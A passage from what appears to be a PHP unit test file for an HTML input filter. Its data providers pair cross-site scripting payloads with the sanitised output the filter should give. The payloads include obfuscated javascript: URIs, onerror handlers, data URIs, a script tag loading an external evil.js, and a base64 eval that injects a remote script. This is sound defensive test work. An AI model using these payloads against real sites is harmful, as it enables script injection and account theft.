                'From generic cases',
            ],
        ];

        return array_merge(self::casesGeneric(), $casesSpecific);
    }

    /**
     * Execute a test case on clean() called as member with custom filter settings.
     *
     * @param   string  $type     The type of input
     * @param   string  $data     The input
     * @param   string  $expect   The expected result for this test.
     * @param   string  $message  The failure message identifying the source of the test case.
     *
     * @return  void
     */
    #[DataProvider('allowClass')]
    public function testCleanWithClassAllowed($type, $data, $expect, $message)
    {
        $this->assertEquals(
            $expect,
            (new InputFilter([], ['class'], 0, 0))->clean($data, $type),
            $message
        );
    }

    /**
     * Produces the array of test cases for the allowed class attribute img tag test run.
     *
     * @return  array  Two dimensional array of test cases. Each row consists of three values
     *                 The first is the type of input data, the second is the actual input data,
     *                 the third is the expected result of filtering, and the fourth is
     *                 the failure message identifying the source of the data.
     */
    public static function allowClassImg(): array
    {
        $casesSpecific = [
            'Kill script' => [
                '',
                '<img src="javascript:alert();" />',
                '<img />',
                'From specific cases',
            ],
            'Kill html data uris' => [
                '',
                '<a href="data:text/html,<script>alert(1)</script>">Data link</a>',
                'Data link',
                'From specific cases',
            ],
            'Nested tags' => [
                '',
                '<em><strong>Fred</strong></em>',
                'Fred',
                'From specific cases',
            ],
            'Nested tags 02' => [
                '',
                '<em><strong>Φρεντ</strong></em>',
                'Φρεντ',
                'From specific cases',
            ],
            'Nested tags with utf-8 multibyte persian characters' => [
                '',
                '<em><strong>محمد</strong></em>',
                'محمد',
                'From specific utf-8 multibyte cases',
            ],
            'Malformed Nested tags' => [
                '',
                '<em><strongFred</strong></em>',
                'strongFred',
                'From specific cases',
            ],
            'Malformed Nested tags inversed' => [
                '',
                '</scr>class=;pagebreak" title=" title"<strongFred<figure />',
                'class=;pagebreak" title=" title"strongFred',
                'From generic cases',
            ],
            'Malformed Nested tags with utf-8 multibyte persian characters' => [
                '',
                '<em><strongمحمد</strong></em>',
                'strongمحمد',
                'From specific utf-8 multibyte cases',
            ],
            'Unquoted Attribute Without Space' => [
                '',
                '<img class=myclass height=300 >',
                '<img class="myclass" />',
                'From specific cases',
            ],
            'Unquoted Attribute' => [
                '',
                '<img class = myclass  height = 300/>',
                '<img />',
                'From specific cases',
            ],
            'Single quoted Attribute' => [
                '',
                '<img class=\'myclass\' height=\'300\' />',
                '<img class="myclass" />',
                'From specific cases',
            ],
            'Attribute is zero' => [
                '',
                '<img class=0 height=0 />',
                '<img class="0" />',
                'From specific cases',
            ],
            'Attribute value missing' => [
                '',
                '<img class= height= />',
                '<img class="" />',
                'From specific cases',
            ],
            'Attribute without =' => [
                '',
                '<img ismap class />',
                '<img />',
                'From specific cases',
            ],
            'Attribute with newline' => [
                '',
                "<span title=\"foo\nbar\">Foo</span>",
                "Foo",
                'From specific cases',
            ],
            'Attribute with tab in html data uri' => [
                '',
                "<a href=\"data:text/\thtml;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">Data link</a>",
                "Data link",
                'From generic cases',
            ],
            'Bad Attribute Name' => [
                '',
                '<br 300 />',
                '',
                'From specific cases',
            ],
            'tracker9725' => [
                // Test for recursion with single tags
                'string',
                '<img class="one two" />',
                '<img class="one two" />',
                'From specific cases',
            ],
            'class with no =' => [
                // Test for recursion with single tags
                'string',
                '<img class />',
                '<img />',
                'From specific cases',
            ],
            'Attribute with dash' => [
                'string',
                '<img data-value="1" />',
                '<img />',
                'From generic cases',
            ],
        ];

        return array_merge(self::casesGeneric(), $casesSpecific);
    }

    /**
     * Execute a test case on clean() called as member with custom filter settings.
     *
     * @param   string  $type     The type of input
     * @param   string  $data     The input
     * @param   string  $expect   The expected result for this test.
     * @param   string  $message  The failure message identifying the source of the test case.
     *
     * @return  void
     */
    #[DataProvider('allowClassImg')]
    public function testCleanWithImgAndClassAllowed($type, $data, $expect, $message)
    {
        $this->assertEquals(
            $expect,
            (new InputFilter(['img'], ['class'], 0, 0))->clean($data, $type),
            $message
        );
    }

    /**
     * Produces the array of test cases for the plain blocked data test run.
     *
     * @return  array  Two dimensional array of test cases. Each row consists of three values
     *                 The first is the type of input data, the second is the actual input data,
     *                 the third is the expected result of filtering, and the fourth is
     *                 the failure message identifying the source of the data.
     */
    public static function blocked(): array
    {
        $quotesInText1 = '<p class="my_class">This is a = "test" ' .
            '<a href="http://mysite.com" img="my_image">link test</a>. This is some more text.</p>';
        $quotesInText2 = '<p class="my_class">This is a = "test" ' .
            '<a href="http://mysite.com" img="my_image">link test</a>. This is some more text.</p>';
        $normalNested1 = '<p class="my_class">This is a <a href="http://mysite.com" img = "my_image">link test</a>.' .
            ' This is <span class="myclass" font = "myfont" > some more</span> text.</p>';
        $normalNested2 = '<p class="my_class">This is a <a href="http://mysite.com" img="my_image">link test</a>. ' .
            'This is <span class="myclass" font="myfont"> some more</span> text.</p>';

        $casesSpecific = [
            'Kill script with numeric line feed &#10;' => [
                'string',
                '<a href="java&#10;script:alert(1)">click</a>',
                '<a>click</a>',
                'From XSS bypass issues - numeric LF',
            ],
            'Kill script with hex line feed &#xA;' => [
                'string',
                '<a href="java&#xA;script:alert(1)">click</a>',
                '<a>click</a>',
                'From XSS bypass issues - hex LF',
            ],
            'Kill script with NewLine entity' => [
                'string',
                '<a href="java&NewLine;script:alert(1)">click</a>',
                '<a>click</a>',
                'From XSS bypass issues - &NewLine;',
            ],
            'security_tracker_24802_a' => [
                '',
                '<img src="<img src=x"/onerror=alert(1)//">',
                '<img src="&lt;img src=x&quot;/onerror=alert(1)//" />',
                'From specific cases',
            ],
            'security_tracker_24802_b' => [
                '',
                '<img src="<img src=x"/onerror=alert(1)"//>"',
                'img src="&lt;img src=x&quot;/onerror=alert(1)&quot;//&gt;"',
                'From specific cases',
            ],
            'security_tracker_24802_c' => [
                '',
                '<img src="<img src=x"/onerror=alert(1)"//>',
                'img src="&lt;img src=x&quot;/onerror=alert(1)&quot;//&gt;"',
                'From specific cases',
            ],
            'security_tracker_24802_d' => [
                '',
                '<img src="x"/onerror=alert(1)//">',
                '<img src="x&quot;/onerror=alert(1)//" />',
                'From specific cases',
            ],
            'security_tracker_24802_e' => [
                '',
                '<img src=<img src=x"/onerror=alert(1)//">',
                'img src=<img src="x/onerror=alert(1)//" />',
                'From specific cases',
            ],
            'empty_alt' => [
                'string',
                '<img alt="" src="my_source" />',
                '<img alt="" src="my_source" />',
                'Test empty alt attribute',
            ],
            'disabled_no_equals_a' => [
                'string',
                '<img disabled src="my_source" />',
                '<img src="my_source" />',
                'Test empty alt attribute',
            ],
            'disabled_no_equals_b' => [
                'string',
                '<img alt="" disabled src="aaa" />',
                '<img alt="" src="aaa" />',
                'Test empty alt attribute',
            ],
            'disabled_no_equals_c' => [
                'string',
                '<img disabled />',
                '<img />',
                'Test empty alt attribute',
            ],
            'disabled_no_equals_d' => [
                'string',
                '<img height="300" disabled />',
                '<img height="300" />',
                'Test empty alt attribute',
            ],
            'disabled_no_equals_e' => [
                'string',
                '<img height disabled />',
                '<img />',
                'Test empty alt attribute',
            ],
            'test_nested' => [
                'string',
                '<img src="<img src=x"/onerror=alert(1)//>" />',
                '<img src="&lt;img src=x&quot;/onerror=alert(1)//&gt;" />',
                'Test empty alt attribute',
            ],
            'infinite_loop_a' => [
                'string',
                '<img src="x" height = "zzz" />',
                '<img src="x" height="zzz" />',
                'Test empty alt attribute',
            ],
            'infinite_loop_b' => [
                'string',
                '<img src = "xxx" height = "zzz" />',
                '<img src="xxx" height="zzz" />',
                'Test empty alt attribute',
            ],
            'quotes_in_text' => [
                'string',
                $quotesInText1,
                $quotesInText2,
                'Test valid nested tag',
            ],
            'normal_nested' => [
                'string',
                $normalNested1,
                $normalNested2,
                'Test valid nested tag',
            ],
            'hanging_quote' => [
                'string',
                "<img src=\' />",
                '<img src="" />',
                'From specific cases',
            ],
            'hanging_quote2' => [
                'string',
                '<img src slkdjls " this is "more " stuff',
                'img src slkdjls " this is "more " stuff',
                'From specific cases',
            ],
            'hanging_quote3' => [
                'string',
                "<img src=\"\' />",
                'img src="\\\' /&gt;"',
                'From specific cases',
            ],
            'tracker25558a' => [
                'string',
                '<SCRIPT SRC=http://jeffchannell.com/evil.js#<B />',
                'SCRIPT SRC=http://jeffchannell.com/evil.js#<B />',
                'Test mal-formed element from 25558a',
            ],
            'tracker25558b' => [
                'string',
                '<IMG STYLE="xss:expression(alert(\'XSS\'))" />',
                '<IMG style="xss(alert(\'XSS\'))" />',
                'Test mal-formed element from 25558b',
            ],
            'tracker25558c' => [
                'string',
                '<IMG STYLE="xss:expr/*XSS*/ession(alert(\'XSS\'))" />',
                '<IMG style="xss(alert(\'XSS\'))" />',
                'Test mal-formed element from 25558b',
            ],
            'tracker25558d' => [
                'string',
                '<IMG STYLE="xss:expr/*XSS*/ess/*another comment*/ion(alert(\'XSS\'))" />',
                '<IMG style="xss(alert(\'XSS\'))" />',
                'Test mal-formed element from 25558b',
            ],
            'tracker25558e' => [
                'string',
                '<b><script<b></b><alert(1)</script </b>',
                '<b>script<b></b>alert(1)/script</b>',
                'Test mal-formed element from 25558e',
            ],
            'security_20110329a' => [
                'string',
                "<img src='<img src='///'/> ",
                "<img src=\"'&lt;img\" src=\"'///'/\" /> ",
                'From specific cases',
            ],
            'html_01' => [
                'html',
                '<div>Hello</div>',
                '<div>Hello</div>',
                'Generic test case for HTML cleaning',
            ],
            'tracker26439a' => [
                'string',
                '<p>equals quote =" inside valid tag</p>',
                '<p>equals quote =" inside valid tag</p>',
                'Test quote equals inside valid tag',
            ],
            'tracker26439b' => [
                'string',
                "<p>equals quote =' inside valid tag</p>",
                "<p>equals quote =' inside valid tag</p>",
                'Test single quote equals inside valid tag',
            ],
            'forward_slash' => [
                '',
                '<textarea autofocus /onfocus=alert(1)>',
                '<textarea />',
                'Test for detection of leading forward slashes in attributes',
            ],
            'tracker25558f' => [
                'string',
                '<a href="javas&Tab;cript:alert(&tab;document.domain&TaB;)">Click Me</a>',
                '<a>Click Me</a>',
                'Test mal-formed element from 25558f',
            ],
            'Attribute with dash' => [
                'string',
                '<img data-value="1" />',
                '<img data-value="1" />',
                'From generic cases',
            ],
        ];

        return array_merge(self::casesGeneric(), $casesSpecific);
    }

    /**
     * Execute a test case with clean() default blocked filter settings (strips bad tags).
     *
     * @param   string  $type     The type of input
     * @param   string  $data     The input
     * @param   string  $expect   The expected result for this test.
     * @param   string  $message  The failure message identifying the source of the test case.
     *
     * @return  void
     */
    #[DataProvider('blocked')]
    public function testCleanWithDefaultBlockedProperties($type, $data, $expect, $message)
    {
        $this->assertEquals(
            $expect,
            (new InputFilter([], [], 1, 1))->clean($data, $type),
            $message
        );
    }

    /**
     * Produces the array of test cases for the blocked img tag test run.
     *
     * @return  array  Two dimensional array of test cases. Each row consists of three values
     *                 The first is the type of input data, the second is the actual input data,
     *                 the third is the expected result of filtering, and the fourth is
     *                 the failure message identifying the source of the data.
     */
    public static function blockedImg(): array
    {
        $security20110328String = "<img src='<img src='/onerror=" .
            "eval(atob(/KGZ1bmN0aW9uKCl7dHJ5e3ZhciBkPWRvY3VtZW50LGI9ZC5ib2R5LHM9ZC5jcmVhdGVFbGV" .
            "tZW50KCdzY3JpcHQnKTtzLnNldEF0dHJpYnV0ZSgnc3JjJywnaHR0cDovL2hhLmNrZXJzLm9yZy94c3MuanMnKTtiLmFwcGVuZENoaWxkKHMpO31jYXRjaChlKXt9fSkoKTs=" .
            "/.source))//'/> ";

        $casesSpecific = [
            'Kill script with numeric line feed &#10;' => [
                'string',
                '<a href="java&#10;script:alert(1)">click</a>',
                '<a>click</a>',
                'From XSS bypass issues - numeric LF',
            ],
            'Kill script with hex line feed &#xA;' => [
                'string',
                '<a href="java&#xA;script:alert(1)">click</a>',
                '<a>click</a>',
                'From XSS bypass issues - hex LF',
            ],
            'Kill script with NewLine entity' => [
                'string',
                '<a href="java&NewLine;script:alert(1)">click</a>',
                '<a>click</a>',
                'From XSS bypass issues - &NewLine;',
            ],
            'Kill script' => [
                '',
                '<img src="javascript:alert();" />',
                '',
                'From specific cases',
            ],
            'Kill script with tab' => [
                '',
                "<img src=\"java\tscript:alert();\" />",
                '',
                'From specific cases',
            ],
            'Kill script with encoded tab' => [
                '',
                "<img src=\"java&#x09;script:alert();\" />",
                '',
                'From specific cases',
            ],
            'Kill script with space' => [
                '',
                '<img src="java script:alert();" />',
                '',
                'From specific cases',
            ],
            'Kill script with newline entity' => [
                '',
                '<img src="java&NewLine;script:alert();" />',
                '',
                'From specific cases',
            ],
            'Unquoted Attribute Without Space' => [
                '',
                '<img height=300>',
                '',
                'From specific cases',
            ],
            'Unquoted Attribute' => [
                '',
                '<img height=300 />',
                '',
                'From specific cases',
            ],
            'Single quoted Attribute' => [
                '',
                '<img height=\'300\' />',
                '',
                'From specific cases',
            ],
            'Attribute is zero' => [
                '',
                '<img height=0 />',
                '',
                'From specific cases',
            ],
            'Attribute value missing' => [
                '',
                '<img height= />',
                '',
                'From specific cases',
            ],
            'Attribute without =' => [
                '',
                '<img height="300" ismap />',
                '',
                'From specific cases',
            ],
            'tracker9725' => [
                // Test for recursion with single tags
                'string',
                '<img class="one two" />',
                '',
                'From specific cases',
            ],
            'security_20110328' => [
                'string',
                $security20110328String,
                ' ',
                'From specific cases',
            ],
        ];

        return array_merge(self::casesGeneric(), $casesSpecific);
    }

    /**
     * Execute a test case with clean() using custom img blocked filter settings (strips bad tags).
     *
     * @param   string  $type     The type of input
     * @param   string  $data     The input
     * @param   string  $expect   The expected result for this test.
     * @param   string  $message  The failure message identifying the source of the test case.
     *
     * @return  void
     */
    #[DataProvider('blockedImg')]
    public function testCleanWithImgBlocked($type, $data, $expect, $message)
    {
        $this->assertEquals(
            $expect,
            (new InputFilter(['img'], [], 1, 1))->clean($data, $type),
            $message
        );
    }

    /**
     * Produces the array of test cases for the blocked class attribute test run.
     *
     * @return  array  Two dimensional array of test cases. Each row consists of three values
     *                 The first is the type of input data, the second is the actual input data,
     *                 the third is the expected result of filtering, and the fourth is
     *                 the failure message identifying the source of the data.
     */
    public static function blockedClass(): array
    {
        $casesSpecific = [
            'Kill script with numeric line feed &#10;' => [
                'string',
                '<a href="java&#10;script:alert(1)">click</a>',
                '<a>click</a>',
                'From XSS bypass issues - numeric LF',
            ],
            'Kill script with hex line feed &#xA;' => [
                'string',
                '<a href="java&#xA;script:alert(1)">click</a>',
                '<a>click</a>',
                'From XSS bypass issues - hex LF',
            ],
            'Kill script with NewLine entity' => [
                'string',
                '<a href="java&NewLine;script:alert(1)">click</a>',
                '<a>click</a>',
                'From XSS bypass issues - &NewLine;',
            ],
            'tracker9725' => [
                // Test for recursion with single tags
                'string',
                '<img class="one two" />',
                '<img />',
                'From specific cases',
            ],
            'tracker15673' => [
                'raw',
                '<ul>
<li><a href="../">презентация</a>)</li>
<li>Елфимова О.Т. Разработка системы отделения космического аппарата Метеор-М в системе MSC.Adams<a style="color: maroon;" href="../../pub/diplom_labors/2016/2016_Elfimova_O_rpz.pdf">диплом</a></li>
</ul>',
                '<ul>
<li><a href="../">презентация</a>)</li>
<li>Елфимова О.Т. Разработка системы отделения космического аппарата Метеор-М в системе MSC.Adams<a style="color: maroon;" href="../../pub/diplom_labors/2016/2016_Elfimova_O_rpz.pdf">диплом</a></li>
</ul>',
                'From generic cases',
            ],
            'tracker15673a' => [
                'string',
                '<ul>
<li><a href="../">презентация</a>)</li>
<li>Елфимова О.Т. Разработка системы отделения космического аппарата Метеор-М в системе MSC.Adams<a style="color: maroon;" href="../../pub/diplom_labors/2016/2016_Elfimova_O_rpz.pdf">диплом</a></li>
</ul>',
                '<ul>
<li><a href="../">презентация</a>)</li>
<li>Елфимова О.Т. Разработка системы отделения космического аппарата Метеор-М в системе MSC.Adams<a style="color: maroon;" href="../../pub/diplom_labors/2016/2016_Elfimova_O_rpz.pdf">диплом</a></li>
</ul>',
                'From generic cases',
            ],
            'tracker15673b' => [
                'string',
                '<h3>Инженеры</h3>
<ul>
<li>Агасиев Т.А. "Программная система для автоматизированной настройки параметров алгоритмов оптимизации"<br />(<a class="text" href="/pub/diplom_labors/2016/2016_Agasiev_T_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Agasiev_T_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Логунова А.О. "Исследование и разработка программного обеспечения определения параметров электрокардиограмм"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Logunova_A_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Logunova_A_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Спасёнов А.Ю. "Разработка экспериментального программного комплекса анализа и интерпретации электрокардиограмм"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Spasenov_A_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Spasenov_A_prezentation.pdf">презентация</a>)</li>
<li>Щетинин В.Н. "Имитационное моделирование эксперимента EXPERT физики радиоактивных пучков"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Shhetinin_V_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Shhetinin_V_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Елфимова О.Т. "Разработка системы отделения космического аппарата "Метеор-М" в системе MSC.Adams" <br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Elfimova_O_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Elfimova_O_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Ранкова А.В. "Исследование и разработка методов и алгоритмов распознавания и селекции наземных стационарных объектов"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Rankova_A_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Rankova_A_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
</ul>',
                '<h3>Инженеры</h3>
<ul>
<li>Агасиев Т.А. "Программная система для автоматизированной настройки параметров алгоритмов оптимизации"<br />(<a href="/pub/diplom_labors/2016/2016_Agasiev_T_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Agasiev_T_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Логунова А.О. "Исследование и разработка программного обеспечения определения параметров электрокардиограмм"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Logunova_A_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Logunova_A_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Спасёнов А.Ю. "Разработка экспериментального программного комплекса анализа и интерпретации электрокардиограмм"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Spasenov_A_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Spasenov_A_prezentation.pdf">презентация</a>)</li>
<li>Щетинин В.Н. "Имитационное моделирование эксперимента EXPERT физики радиоактивных пучков"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Shhetinin_V_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Shhetinin_V_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Елфимова О.Т. "Разработка системы отделения космического аппарата "Метеор-М" в системе MSC.Adams" <br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Elfimova_O_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Elfimova_O_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Ранкова А.В. "Исследование и разработка методов и алгоритмов распознавания и селекции наземных стационарных объектов"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Rankova_A_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Rankova_A_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
</ul>',
                'From generic cases',
            ],
            'tracker15673c' => [
                'raw',
                '<h3>Инженеры</h3>
<ul>
<li>Агасиев Т.А. "Программная система для автоматизированной настройки параметров алгоритмов оптимизации"<br />(<a class="text" href="/pub/diplom_labors/2016/2016_Agasiev_T_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Agasiev_T_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Логунова А.О. "Исследование и разработка программного обеспечения определения параметров электрокардиограмм"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Logunova_A_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Logunova_A_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Спасёнов А.Ю. "Разработка экспериментального программного комплекса анализа и интерпретации электрокардиограмм"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Spasenov_A_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Spasenov_A_prezentation.pdf">презентация</a>)</li>
<li>Щетинин В.Н. "Имитационное моделирование эксперимента EXPERT физики радиоактивных пучков"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Shhetinin_V_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Shhetinin_V_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Елфимова О.Т. "Разработка системы отделения космического аппарата "Метеор-М" в системе MSC.Adams" <br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Elfimova_O_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Elfimova_O_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Ранкова А.В. "Исследование и разработка методов и алгоритмов распознавания и селекции наземных стационарных объектов"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Rankova_A_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Rankova_A_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
</ul>',
                '<h3>Инженеры</h3>
<ul>
<li>Агасиев Т.А. "Программная система для автоматизированной настройки параметров алгоритмов оптимизации"<br />(<a class="text" href="/pub/diplom_labors/2016/2016_Agasiev_T_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Agasiev_T_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Логунова А.О. "Исследование и разработка программного обеспечения определения параметров электрокардиограмм"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Logunova_A_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Logunova_A_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Спасёнов А.Ю. "Разработка экспериментального программного комплекса анализа и интерпретации электрокардиограмм"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Spasenov_A_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Spasenov_A_prezentation.pdf">презентация</a>)</li>
<li>Щетинин В.Н. "Имитационное моделирование эксперимента EXPERT физики радиоактивных пучков"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Shhetinin_V_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Shhetinin_V_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Елфимова О.Т. "Разработка системы отделения космического аппарата "Метеор-М" в системе MSC.Adams" <br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Elfimova_O_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Elfimova_O_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
<li>Ранкова А.В. "Исследование и разработка методов и алгоритмов распознавания и селекции наземных стационарных объектов"<br />(<a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Rankova_A_rpz.pdf" target="_blank" rel="noopener noreferrer">диплом</a>, <a style="color: maroon;" href="/pub/diplom_labors/2016/2016_Rankova_A_prezentation.pdf" target="_blank" rel="noopener noreferrer">презентация</a>)</li>
</ul>',
                'From generic cases',
            ],
            'tracker15673d' => [
                'raw',
                '<li><strong>Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°</strong>. Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°-Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°. Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° â€“ Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°, Ð°Ð°Ð°Ð° Ð°Ð°Ð° Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°. Ð° Ð°Ð°Ð°, Ð°Ð°Ð° Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°, Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°, Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð° Ð°Ð°Ð° â€“ Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°. Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°, Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð° â€“ Ð°Ð°Ð°Ð°Ñ‘Ð° Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°, Ð° Ð°Ð° Ð°Ð°Ð°Ð°Ð°-Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°. Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð° Ð°Ð°, Ð°Ð°Ð° Ð°Ð°Ð° Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° â€“ Ð°Ð° Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð° Ð°Ð°Ð°Ð°Ð°Ð°Ð°Ð°.</li>
</ol>
